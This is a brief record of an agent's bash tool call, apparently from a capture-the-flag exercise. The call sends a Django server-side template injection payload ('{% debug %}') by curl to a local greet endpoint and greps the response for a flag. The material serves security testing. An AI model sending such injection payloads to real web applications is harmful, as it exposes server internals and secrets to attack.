# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 用{{request.GET.name}}触发debug回显确认flag","directly_call_identifier":"ssti_confirm_flag_output","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"curl -s --noproxy '*' -H 'Host: localhost' 'http://127.0.0.1:32779/greet/?name=%7B%25+debug+%25%7D' 2\u003e/dev/null | grep -oP \"flag\\{[^}]+\\}\"","shell":"bash","timeout":10}}
```

